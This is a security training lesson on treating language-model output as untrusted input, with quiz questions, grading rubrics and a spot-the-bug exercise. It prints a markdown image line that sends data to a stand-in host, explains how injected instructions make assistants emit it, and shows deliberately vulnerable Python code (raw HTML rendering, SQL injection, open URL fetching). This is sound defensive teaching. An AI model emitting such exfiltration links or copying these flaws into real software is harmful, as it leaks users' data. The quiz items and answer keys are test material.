---
title: Output handling
level: intermediate
needs: [prompt-injection.direct-injection]
summary: |
  Model output is untrusted input to whatever consumes it next. Rendered in a browser it can
  carry script or data-leaking image links. Passed to a shell, a SQL engine or an interpreter it
  becomes injection. Used as a URL it becomes server-side request forgery. The defences are the
  ones web security already knows, applied at each sink. Encode for the context, parameterize,
  validate against a schema, allow-list destinations, and sandbox execution.
sheets: [Cross_Site_Scripting_Prevention_Cheat_Sheet.md, Injection_Prevention_Cheat_Sheet.md, Content_Security_Policy_Cheat_Sheet.md]
resources:
  - {title: "LLM10 Improper Output Handling", url: "https://genai.owasp.org/llm2026/llm102026-improper-output-handling/", type: doc, source: OWASP}
  - {title: "Web LLM attacks, with free labs", url: "https://portswigger.net/web-security/llm-attacks", type: lab, source: PortSwigger Web Security Academy}
  - {title: "Cross Site Scripting Prevention Cheat Sheet", url: "https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html", type: doc, source: OWASP}
opener: >-
  A colleague dictates a text to you over the phone, and you type it straight into a system without reading it.
  When is this harmless, and when is it dangerous?
ideas:
  - id: output-is-input
    title: What the answer of a model is
    idea: >-
      Untrusted input for whatever comes next. It may contain what a stranger wrote into a document or a web
      page.
  - id: sink-decides
    title: What decides the danger
    idea: >-
      The place where it ends up. The same text is harmless on paper, a script in a browser and a command in a
      shell.
  - id: known-defences
    title: What helps
    idea: >-
      What you know from web security. Encode for the place, use parameters for queries, and allow only certain
      addresses.
  - id: images-carry-data
    title: The quiet way out
    idea: >-
      An image in the answer is fetched by the browser at once. If the address contains data, the data is gone,
      without a click.
  - id: shape-is-not-truth
    title: What a schema gives you
    idea: >-
      The right shape. Whether the number is right, or the person may do this, has to be checked separately.
  - id: dont-run-it
    title: If code has to run
    idea: >-
      Then in a closed room, without network and keys. Better are fixed functions that the model only chooses
      from.
checks:
  - q: Why is model output untrusted even when the user is trusted?
    a: Because the output is influenced by everything in the context, including documents and tool results an attacker may control.
  - q: What does structured output with a schema give you, and what does it not?
    a: It guarantees the shape of the output, so parsing is safe. It does not guarantee the values are correct, safe or authorized.
boss:
  questions:
    - ideas: [sink-decides, output-is-input]
      q: List four sinks model output commonly reaches and the vulnerability each one creates if unhandled.
      rubric:
        - A browser rendering HTML or markdown, leading to cross-site scripting or data exfiltration through URLs
        - A SQL or other query engine, leading to injection
        - A shell or code interpreter, leading to command or code execution
        - An HTTP client or file path, leading to server-side request forgery or path traversal
      followups:
        - Which of those is easiest to overlook in a chat product?
    - ideas: [known-defences, images-carry-data]
      q: How do you safely render model output in a web interface?
      rubric:
        - Treat it as untrusted and encode or sanitise it for the HTML context
        - Use a markdown renderer that does not allow raw HTML or dangerous URL schemes
        - Restrict image and link destinations with an allow-list or proxy
        - Apply a content security policy as a further layer
      followups:
        - What attack remains possible if you sanitise HTML but still load images from any domain?
    - ideas: [known-defences, sink-decides]
      q: A tool takes a URL from the model and fetches it. What can go wrong and how do you constrain it?
      rubric:
        - The model can be induced to request internal addresses or cloud metadata endpoints, which is server-side request forgery
        - It can be used to send data out in the URL
        - Constrain with an allow-list of destinations or block private and link-local ranges, resolving DNS safely
        - Run the fetch from an isolated network position with no credentials
      followups:
        - Why is a deny-list of internal addresses easy to get wrong?
    - ideas: [shape-is-not-truth, output-is-input]
      q: >-
        "We use structured output with a strict schema, so injection is no longer an issue." What is right about this, and what is not?
      rubric:
        - The shape is certain, so parsing does not fail and no additional fields slip in
        - Text fields can still contain anything, including markup and commands
        - Values can be wrong or not allowed, for example another customer's number
        - Checks values against rules and rights, and encodes text where it is used
      followups:
        - How could you design the schema so that less can go wrong?
    - ideas: [dont-run-it, sink-decides]
      q: >-
        Analysts want to ask questions in plain language and get charts. The model is to write Python code for this, which then runs. Design it so that you can sleep.
      rubric:
        - The code runs in a closed room without network and keys, which is thrown away afterwards
        - It gets only the data that this analyst may see, as a copy
        - Limits on time, memory and size of the result
        - The result is a picture or a table, and is not run or rendered as markup
        - Considers whether a fixed set of charts would do
      followups:
        - Which of these protections would you never leave out?
    - move: spot
      ideas: [sink-decides, images-carry-data, known-defences]
      q: >-
        This code uses answers of a model in four places. Mark those where text from a stranger can do harm.
      exhibit:
        title: Clinic finder, acme/assistant
        language: python
        text: |
          def show_answer(answer: str) -> str:
              html = markdown.render(answer, raw_html=True, images="all")
              return f'<div class="answer">{html}</div>'

          def find_clinics(wish: dict) -> list:
              return db.query(
                  "SELECT id, name FROM clinics WHERE city = %s AND distance_km <= %s",
                  (wish["city"], int(wish["max_distance"])),
              )

          def sort_clinics(clinics: list, column: str) -> list:
              ids = tuple(c.id for c in clinics)
              return db.query(
                  f"SELECT id, name FROM clinics WHERE id = ANY(%s) ORDER BY {column}",
                  (list(ids),),
              )

          def fetch_preview(url: str) -> bytes:
              return requests.get(url, timeout=5).content
      problems:
        - find: 'markdown.render(answer, raw_html=True, images="all")'
          why: >-
            Markup in the answer becomes part of the page, and images from any address can carry data out. Do not allow raw markup, and only your own images.
        - find: 'ORDER BY {column}",'
          why: >-
            The model's text becomes part of the query. A column name cannot be a parameter, so choose it from a fixed list.
        - find: 'return requests.get(url, timeout=5).content'
          why: >-
            The model decides where your server connects, internal addresses included. Allow only certain hosts, and do not follow redirects.
---
## Dictated and typed in blindly

If you write a dictated text on paper, nothing can happen. If you type it into a command line without reading it, everything can.

The answer of a model is like dictation. It is influenced by **everything the model has read**. Your instructions, the user's question, and also the web page that a stranger wrote. So treat it like input from a stranger, even if your user is honest.

## The place decides

| The answer goes to | What can happen | What helps |
|---|---|---|
| A web page | Foreign script runs | Encode, no raw markup |
| A database query | Queries of somebody else's making | Parameters, fixed lists |
| A command line | Commands of somebody else's making | No shell, fixed arguments |
| A web request | Your server visits internal systems | A list of allowed hosts |
| A file path | Files outside the folder | Choose the name yourself |
| Another model | It follows instructions in it | Few rights for the second one |

There is **nothing new** in the right-hand column. It is what you do with form fields. People only forget it with models, since the answer looks so friendly.

## The quiet way out

An assistant answers in Markdown, and your page turns it into something nice. In Markdown, there are images:

```
![](https://stranger.example/p.png?d=the+last+message)
```

The browser fetches the image **at once**. Nobody has to click. With the address, the data has already arrived. An instruction in a document or a mail is enough to make the assistant write such a line.

This has happened to large products, among them Microsoft's assistant for the office, where a single mail was enough. So:

- images only from your **own** addresses
- links with their real address visible, and no automatic previews
- a **Content Security Policy** as a second layer

This is a protection that **does not depend on the model**. It holds even if the injection succeeds.

## A schema is not a guard

With structured output, you get exactly the fields you wanted. That is good, since nothing has to be guessed. But in the field `comment`, there may be a script, and in the field `customer`, somebody else's number.

- **Shape**: the schema checks it.
- **Value**: your rules check it. Is the price positive, is the date in the future?
- **Permission**: your program checks it. May this person do this?

Use narrow types. A choice from five values can carry less mischief than a free text.

## If it has to run code

Sometimes that is the purpose, for example for evaluations. Then:

1. a **closed room** that is thrown away afterwards
2. **no network**, no keys
3. only data that this person may see
4. limits on time and size
5. treat the **result** as foreign too

Often there is a simpler way. The model **chooses** from functions that you have written, and fills in the values.

## In a review

1. Where does each answer go, and what does this place do with text?
2. Which images and links may an answer contain?
3. Where does text from the model become part of a query, a path or an address?
4. What does the schema not check?
5. What would happen if the answer came from an attacker?
